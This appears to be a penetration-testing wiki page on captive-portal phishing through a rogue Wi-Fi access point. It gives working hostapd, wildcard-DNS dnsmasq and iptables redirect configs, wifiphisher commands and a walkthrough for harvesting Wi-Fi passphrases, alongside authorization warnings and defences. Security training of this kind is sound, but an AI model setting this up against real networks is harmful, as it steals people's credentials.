# Captive Portal Attacks

Part of the [Wireless MITM & Rogue Access Points](Readme.md) module — the credential-harvesting layer that turns a rogue access point into a phishing trap.

> **Warning:** Captive-portal phishing captures **real human credentials**. Run it only against SSIDs and users explicitly named in an authorized engagement, with a signed data-handling agreement in place.

## Overview

A **Captive Portal Attack** is a wireless social-engineering technique where an attacker stands up a rogue access point that presents a **fake login/"router firmware update" web page** to any device that connects, harvesting Wi-Fi passphrases or account credentials that the victim is tricked into typing.

It is the credential-collection stage that usually rides on top of an [Evil Twin](Fake-Access-Point(Evil-Twin-Attack).md): deauth the target, they reconnect to the twin, and every web request is redirected to the attacker's portal.

---

## Theory

Legitimate captive portals (hotels, airports, cafés) work by intercepting a client's first HTTP request and redirecting it to a sign-in page before granting internet access. Operating systems actively probe for this using **captive-portal detection** URLs (for example Apple's `captive.apple.com`, Android's `connectivitycheck.gstatic.com`, Windows' `www.msftncsi.com`). When the expected response is missing, the OS **auto-pops a browser** to the portal.

An attacker weaponises this behaviour: by running a rogue AP whose **DNS answers every query with the attacker's own IP** and whose web server returns a convincing login page, the victim's device opens the phishing page **automatically**, with no clicking required. Because the victim already trusts the network name, they often submit their real Wi-Fi password or credentials.

---

## How It Works

1. **Rogue AP** — Broadcast an open (or cloned) SSID with `hostapd`.
2. **DHCP + DNS** — `dnsmasq` leases the client an IP and answers **every** DNS query (wildcard) with the attacker's gateway IP.
3. **Captive-portal trigger** — The client's OS probe fails, so it launches the portal browser.
4. **Phishing page** — A local web server serves a page themed as the real network / router ("enter your Wi-Fi password to reconnect").
5. **Credential capture** — Submitted credentials are logged; the page may show "verifying…" then "connected" to reduce suspicion.
6. **Optional validation** — Harvested Wi-Fi passphrases can be checked against a real captured handshake to confirm they are correct before letting the victim through.

---

## Commands

- `hostapd.conf` — open rogue AP

```conf
interface=wlan0
driver=nl80211
ssid=Airport_Free_WiFi
hw_mode=g
channel=6
```

- Start the access point

```bash
hostapd hostapd.conf
```

- `dnsmasq.conf` — DHCP plus **wildcard DNS** pointing everything at the portal (10.0.0.1)

```conf
interface=wlan0
dhcp-range=10.0.0.10,10.0.0.250,255.255.255.0,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
address=/#/10.0.0.1
```

- Assign the gateway IP and start services

```bash
ip addr add 10.0.0.1/24 dev wlan0
dnsmasq -C dnsmasq.conf -d
```

- Enable IP forwarding and redirect all web traffic to the local portal

```bash
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 80 -j DNAT --to-destination 10.0.0.1:80
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 443 -j DNAT --to-destination 10.0.0.1:80
```

- Serve the portal page (any lightweight server; PHP shown for form capture)

```bash
php -S 10.0.0.1:80 -t /var/www/portal
```

- Automated frameworks that bundle all of the above

```bash
wifiphisher -e "Airport_Free_WiFi" -p firmware-upgrade
```

```bash
wifipumpkin3
```

---

## Example / Lab Walkthrough

Goal: harvest a Wi-Fi passphrase via an auto-launching portal in an isolated lab.

1. In a lab with your own AP/SSID and a test client, capture a legitimate WPA2 handshake first (for later validation).

2. Bring up the rogue AP and services.

```bash
hostapd hostapd.conf &
ip addr add 10.0.0.1/24 dev wlan0
dnsmasq -C dnsmasq.conf -d &
```

3. Apply the DNAT rules and start the portal server hosting a "Router firmware update — re-enter Wi-Fi password" page.

4. Deauth the client off the real AP (see [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md)); it reconnects to the twin and the OS auto-opens the portal.

5. When the victim submits the passphrase, validate it against the captured handshake with `aircrack-ng`; if correct, redirect them to the real network so the ruse ends cleanly.

Expected result: the phishing page opens without user action, the submitted passphrase is logged, and handshake validation confirms it is genuine.

---

## Best Practices

- Only ever run against SSIDs and users **explicitly in scope**; captive-portal phishing captures real human credentials and is highly sensitive.

- Use **handshake validation** so you record only *correct* passphrases and can release the victim, minimising disruption.

- Clone the target's branding faithfully for **awareness testing**, but store harvested secrets encrypted and purge them after reporting.

- Prefer purpose-built frameworks ([Wifiphisher](Wifiphisher.md), [Wifipumpkin3](Wifipumpkin3.md)) for repeatability; they template the portal, DNS, and deauth in one place.

- Log **metadata** (which users connected, whether they submitted) for the awareness report rather than dwelling on the secrets themselves.

---

## Security Considerations

- Captive-portal phishing **bypasses Wi-Fi encryption entirely** — it attacks the human, not the crypto, so WPA2/WPA3 on the *real* network do not prevent it.

- Defences are **HTTPS everywhere / HSTS** (browsers refuse the portal's cert for real domains), user training to distrust unexpected password prompts, **certificate validation** for enterprise networks, and **802.1X** so there is no passphrase to phish.

- WIDS/WIPS can detect the rogue BSSID and duplicate SSID; correlate with the DNS-wildcard behaviour.

- Handling harvested credentials carries legal and privacy obligations; get written authorization and a data-handling agreement before running it.

---

## Troubleshooting

| Symptom | Likely Cause | Fix |
|---|---|---|
| Portal does not auto-open | DNS not wildcarding / probe reaches internet | Ensure `address=/#/10.0.0.1` and block upstream DNS |
| Client gets no IP | DHCP range/interface wrong | Match `dhcp-range` interface to the AP interface |
| HTTPS sites show cert errors instead of portal | Expected — HSTS/TLS protects them | Rely on the HTTP captive-portal probe to trigger the page |
| `hostapd` fails to start | Interface not in AP mode / managed by NetworkManager | `nmcli dev set wlan0 managed no`, kill conflicting `wpa_supplicant` |
| Two DHCP servers conflict | NetworkManager still active | Stop it or unmanage the interface |

---

## References

- hostapd: https://w1.fi/hostapd/
- dnsmasq: https://thekelleys.org.uk/dnsmasq/doc.html
- Wifiphisher: https://wifiphisher.org/
- wifipumpkin3: https://github.com/P0cL4bs/wifipumpkin3

---

## Related
- [Wireless MITM & Rogue Access Points](Readme.md)
- [Fake-Access-Point(Evil-Twin-Attack)](Fake-Access-Point(Evil-Twin-Attack).md) — the rogue AP the portal runs on
- [Credential-Harvesting](Credential-Harvesting.md) — what is done with the captured secrets
- [Hostapd](Hostapd.md) — access-point daemon for the rogue AP
- [dnsmasq](dnsmasq.md) — DHCP and wildcard-DNS backend
- [Wifiphisher](Wifiphisher.md) — automates deauth + captive-portal phishing
- [Wifipumpkin3](Wifipumpkin3.md) — rogue-AP framework with built-in portals
- [WiFi-Pineapple](WiFi-Pineapple.md) — hardware platform for portal attacks
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — drives victims onto the twin
